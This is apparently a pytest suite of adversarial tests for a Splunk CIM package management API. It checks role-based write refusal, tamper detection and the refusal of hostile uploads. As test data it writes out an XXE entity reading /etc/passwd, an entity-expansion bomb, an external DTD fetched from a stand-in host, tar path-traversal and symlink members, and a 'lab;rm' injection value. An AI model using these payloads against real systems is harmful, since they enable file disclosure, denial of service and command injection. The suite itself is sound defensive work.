"""Adversarial checks on the Phase 17c routes (design 7.16, 7.12, 7.17): an API token (admin or
viewer) and a viewer session never write the CIM library, spec bundles or an environment's CIM
state; no route deletes or replaces an upload; every hostile package or bundle is refused with
its reason code and stores nothing; a tampered stored package is never installed; XML with a
DTD is refused at the upload route. Real PostgreSQL; Splunk is faked."""

import dataclasses
import os
import random
import tarfile

import pytest
from cim_helpers import _info, _link, cim_package, hostile_package, spec_bundle
from conftest import api_client, make_user, settings, sign_in

from parsemaxxing.api import app as api
from parsemaxxing.api import cim_api
from parsemaxxing.auth.model import Principal, Role
from parsemaxxing.auth.service import Auth
from parsemaxxing.cim_spec import library
from parsemaxxing.secrets import Kek
from parsemaxxing.settings import AuthSettings
from parsemaxxing.ta_store import PackageStore

RNG = random.SystemRandom()


def fresh() -> str:
    return f"8.{RNG.randint(100, 9999)}.{RNG.randint(0, 9999)}"


def fresh_splunk() -> str:
    return f"10.6.{RNG.randint(100, 9999)}"


@pytest.fixture
def app(pg, pg_dsn, tmp_path):
    pg.conn.execute("DELETE FROM env_cim")
    pg.conn.execute("UPDATE environments SET cim_version = NULL WHERE id = 'lab'")
    pkgs = tmp_path / "packages"
    pkgs.mkdir(mode=0o755)
    s = dataclasses.replace(settings(tmp_path), runs_dir=tmp_path / "runs", packages_dir=pkgs)
    return api.create_app(s, dsn=pg_dsn, migrate=True, kek=Kek(os.urandom(32)))


@pytest.fixture
def admin(app, pg):
    with api_client(app) as c:
        sign_in(c, pg.conn, "ops")
        yield c


class FakeLab:
    def __init__(self):
        self.version, self.installed = None, []

    def installed_cim_version(self):
        return self.version

    def datamodels(self):
        return {}

    def install_cim(self, path, sha256_expected=None):
        self.installed.append(path.read_bytes())
        self.version = library.read_package(path.read_bytes()).version
        return self.version


@pytest.fixture
def lab(monkeypatch):
    fake = FakeLab()
    monkeypatch.setattr(cim_api, "lab_client", lambda request: fake)
    return fake


def token(pg, username: str, role: str) -> str:
    user = make_user(pg.conn, username, role)
    who = Principal(str(user["id"]), username, Role(role), "session", "full", "s")
    raw, _ = Auth(pg.conn, AuthSettings()).create_token(who, "cli", Role(role), 30, "t")
    return raw


def upload(c, data: bytes, path: str = "/cim/library", **form):
    return c.post(path, files={"file": ("pkg.tgz", data)}, data=form)


def counts(pg) -> tuple:
    return tuple(
        pg.conn.execute(f"SELECT count(*) AS n FROM {t}").fetchone()["n"]  # noqa: S608 - fixed names
        for t in ("cim_packages", "cim_models", "spec_bundles", "spec_keys", "env_cim")
    )


def writes(v: str, sv: str) -> list:
    return [
        ("POST", "/cim/library", {"files": {"file": ("p.tgz", cim_package(v))}}),
        ("POST", "/specs", {"files": {"file": ("s.tgz", spec_bundle(sv))}}),
        ("POST", "/specs/collect", {}),
        ("PUT", "/environments/lab/cim", {"json": {"installed_version": v}}),
        ("PUT", "/environments/lab/cim", {"json": {"use_modified": True}}),
        ("POST", "/environments/lab/cim/refresh", {}),
        (
            "POST",
            "/environments/lab/cim/install",
            {"json": {"version": v, "confirm_sha256": "0" * 64}},
        ),
    ]


# --- who may write -----------------------------------------------------------------------------


@pytest.mark.parametrize("role", ["admin", "viewer"])
def test_an_api_token_never_writes(app, pg, lab, role):
    v, sv = fresh(), fresh_splunk()
    before = counts(pg)
    with api_client(app) as c:
        c.headers["Authorization"] = f"Bearer {token(pg, f'cim-{role}-token', role)}"
        assert c.get("/cim/library").status_code == 200  # reads work
        for method, path, kw in writes(v, sv):
            r = c.request(method, path, **kw)
            assert r.status_code in (401, 403), (role, method, path, r.status_code)
    assert counts(pg) == before and lab.installed == []


def test_a_viewer_session_never_writes(app, pg, lab):
    v, sv = fresh(), fresh_splunk()
    before = counts(pg)
    with api_client(app) as c:
        sign_in(c, pg.conn, "cim-watcher", "viewer")
        for method, path, kw in writes(v, sv):
            r = c.request(method, path, **kw)
            assert r.status_code == 403, (method, path, r.status_code)
    assert counts(pg) == before and lab.installed == []


def test_anonymous_gets_nothing(app):
    with api_client(app) as c:
        for path in ("/cim/library", f"/cim/library/{fresh()}", "/specs", "/environments/lab/cim"):
            assert c.get(path).status_code == 401, path


def test_no_route_anywhere_deletes_or_replaces_an_upload(app):
    """Only PUT /environments/{eid}/cim changes CIM state, and it never touches the library."""
    from parsemaxxing.auth.policy import route_policies

    routes = route_policies(app)  # every route, through the included routers
    assert ("POST", "/cim/library") in routes  # the walk reaches the CIM router
    found = [
        (m, p)
        for m, p in routes
        if ("cim" in p.lower() or "spec" in p.lower()) and m in {"DELETE", "PUT", "PATCH"}
    ]
    assert found == [("PUT", "/environments/{eid}/cim")]


def test_a_conflicting_upload_changes_nothing_stored(admin, pg, app):
    v = fresh()
    data = cim_package(v)
    first = upload(admin, data).json()
    rows = pg.conn.execute("SELECT * FROM cim_models WHERE version = %s ORDER BY model", (v,))
    before = rows.fetchall()
    assert upload(admin, cim_package(v, extras=False)).status_code == 409
    after = pg.conn.execute(
        "SELECT * FROM cim_models WHERE version = %s ORDER BY model", (v,)
    ).fetchall()
    assert after == before
    assert PackageStore(app.state.settings.store_root).get(first["sha256"]) == data


# --- hostile packages and bundles ----------------------------------------------------------------


@pytest.mark.parametrize(
    ("kind", "reason"),
    [
        ("traversal_top", "unsafe_path"),
        ("absolute", "unsafe_path"),
        ("hardlink", "link_or_device"),
        ("device", "link_or_device"),
        ("fifo", "link_or_device"),
        ("oversized", "member_too_large"),
        ("too_many_members", "too_many_members"),
        ("too_many_models", "too_many_models"),
        ("deep_json", "model_too_deep"),
        ("version_6_2", "version_not_accepted"),
        ("version_garbage", "version_not_accepted"),
        ("app_conf_without_version", "no_version"),
        ("wrong_app", "unsafe_path"),
        ("test_app_name", "unsafe_path"),
        ("not_a_tar", "not_gzip_tar"),
        ("empty", "not_gzip_tar"),
    ],
)
def test_hostile_packages_via_the_api(admin, pg, app, kind, reason):
    before = counts(pg)
    r = upload(admin, hostile_package(kind))
    assert r.status_code == 422, r.text
    err = r.json()["error"]
    assert err["reason"] == reason and err["code"] == "invalid_request"
    assert "Traceback" not in r.text and str(app.state.settings.store_root) not in r.text
    assert counts(pg) == before
    store = app.state.settings.store_root
    assert not store.exists() or list(PackageStore(store).keys()) == []
    ev = pg.conn.execute(
        "SELECT outcome, detail FROM auth_events WHERE event = 'cim_upload' ORDER BY id DESC"
    ).fetchone()
    assert ev["outcome"] == "failure" and ev["detail"]["reason"] == reason


def test_an_upload_over_the_body_cap_is_refused_before_reading(admin, monkeypatch, pg):
    monkeypatch.setattr(cim_api, "MAX_UPLOAD", 1024)
    before = counts(pg)
    r = upload(admin, cim_package(fresh()))
    assert r.status_code == 413 and counts(pg) == before


def _spec_extra(kind: str) -> list:
    body = b"[x]\nleak = <string>\n"
    if kind == "traversal":
        return [(_info("system/README/../../../../etc/evil.conf.spec", body), body)]
    if kind == "absolute":
        return [(_info("/etc/evil.conf.spec", body), body)]
    if kind == "symlink":
        return [_link("system/README/transforms.conf.spec", "/etc/passwd", tarfile.SYMTYPE)]
    if kind == "hardlink":
        return [_link("system/README/transforms.conf.spec", "/etc/passwd", tarfile.LNKTYPE)]
    if kind == "device":
        return [_link("system/README/null.conf.spec", "", tarfile.CHRTYPE)]
    raise AssertionError(kind)


@pytest.mark.parametrize(
    ("kind", "reason"),
    [
        ("traversal", "unsafe_path"),
        ("absolute", "unsafe_path"),
        ("symlink", "link_or_device"),
        ("hardlink", "link_or_device"),
        ("device", "link_or_device"),
    ],
)
def test_hostile_spec_bundles_via_the_api(admin, pg, kind, reason):
    before = counts(pg)
    r = upload(admin, spec_bundle(fresh_splunk(), extra=_spec_extra(kind)), "/specs")
    assert r.status_code == 422, r.text
    assert r.json()["error"]["reason"] == reason
    assert counts(pg) == before


def test_a_spec_bundle_never_runs_or_keeps_its_scripts(admin, pg):
    """The bundle helper carries system/bin/hook.sh: read past, never stored as a key."""
    v = fresh_splunk()
    assert upload(admin, spec_bundle(v), "/specs").status_code == 201
    rows = pg.conn.execute(
        "SELECT DISTINCT file FROM spec_keys WHERE version = %s", (v,)
    ).fetchall()
    assert all("hook" not in r["file"] and "bin" not in r["file"] for r in rows)


# --- install: stored bytes only ----------------------------------------------------------------


def test_a_tampered_stored_package_is_never_installed(admin, pg, app, lab):
    v = fresh()
    sha = upload(admin, cim_package(v)).json()["sha256"]
    path = PackageStore(app.state.settings.store_root)._path(sha)
    path.chmod(0o644)
    path.write_bytes(cim_package(v, extras=False))
    r = admin.post("/environments/lab/cim/install", json={"version": v, "confirm_sha256": sha})
    assert r.status_code == 409 and r.json()["error"]["message"] == "integrity failed"
    assert lab.installed == []
    ev = pg.conn.execute(
        "SELECT outcome, detail FROM auth_events WHERE event = 'environment_cim_install'"
        " ORDER BY id DESC"
    ).fetchone()
    assert ev["outcome"] == "failure" and ev["detail"]["status"] == 409


def test_a_tampered_stored_package_raises_an_integrity_alert(admin, pg, app, lab):
    """Engine rule (Phase 17b): an integrity failure is a 409, an integrity_failed event and an
    audit alert on every path that reads the package store."""
    v = fresh()
    sha = upload(admin, cim_package(v)).json()["sha256"]
    path = PackageStore(app.state.settings.store_root)._path(sha)
    path.chmod(0o644)
    path.write_bytes(b"tampered")
    body = {"version": v, "confirm_sha256": sha}
    assert admin.post("/environments/lab/cim/install", json=body).status_code == 409
    alerts = pg.conn.execute(
        "SELECT event FROM auth_events WHERE event LIKE '%integrity_failed%'"
    ).fetchall()
    assert alerts, "no integrity alert for a tampered CIM package"


def test_install_of_another_sandbox_is_refused(admin, pg, lab):
    v = fresh()
    upload(admin, cim_package(v))
    pg.conn.execute(
        "INSERT INTO environments (id, name, kind, connected, created_by, updated_by)"
        " VALUES ('sbx2', 'sbx2', 'sandbox', true, 't', 't')"
    )
    r = admin.post(
        "/environments/sbx2/cim/install", json={"version": v, "confirm_sha256": "0" * 64}
    )
    assert r.status_code == 409 and lab.installed == []


@pytest.mark.parametrize("eid", ["../lab", "lab%2f..%2fx", "LAB", "lab;rm", "a" * 80])
def test_environment_ids_in_paths_are_validated(admin, eid):
    r = admin.post(
        f"/environments/{eid}/cim/install", json={"version": fresh(), "confirm_sha256": "0" * 64}
    )
    assert r.status_code in (404, 422)


# --- intake: XML with a DTD ---------------------------------------------------------------------


@pytest.mark.parametrize(
    "prolog",
    [
        '<!DOCTYPE e [<!ENTITY x SYSTEM "file:///etc/passwd">]>',
        '<!DOCTYPE e [<!ENTITY a "aaaa"><!ENTITY b "&a;&a;&a;&a;">]>',
        '<!DOCTYPE e SYSTEM "http://203.0.113.5/evil.dtd">',
        '<!doctype e [<!ENTITY x "y">]>',
    ],
    ids=["xxe", "expansion", "external", "lowercase"],
)
def test_xml_with_a_dtd_is_refused_at_the_upload_route(admin, pg, prolog):
    body = '<?xml version="1.0"?>\n' + prolog + "\n"
    body += "".join(f"<e><user>u{i}</user></e>\n" for i in range(60))
    jobs = pg.conn.execute("SELECT count(*) AS n FROM jobs").fetchone()["n"]
    r = admin.post("/uploads", files={"file": ("events.xml", body.encode())})
    assert r.status_code == 422, r.text
    assert "DTD" in r.json()["error"]["message"]
    assert pg.conn.execute("SELECT count(*) AS n FROM jobs").fetchone()["n"] == jobs


def test_a_dtd_hidden_after_utf16_encoding_is_refused(admin, pg):
    body = '<?xml version="1.0" encoding="UTF-16"?>\n<!DOCTYPE e [<!ENTITY x "y">]>\n'
    body += "".join(f"<e><user>u{i}</user></e>\n" for i in range(60))
    raw = b"\xff\xfe" + body.encode("utf-16-le")
    r = admin.post("/uploads", files={"file": ("events.xml", raw)})
    assert r.status_code == 422 and "DTD" in r.json()["error"]["message"]
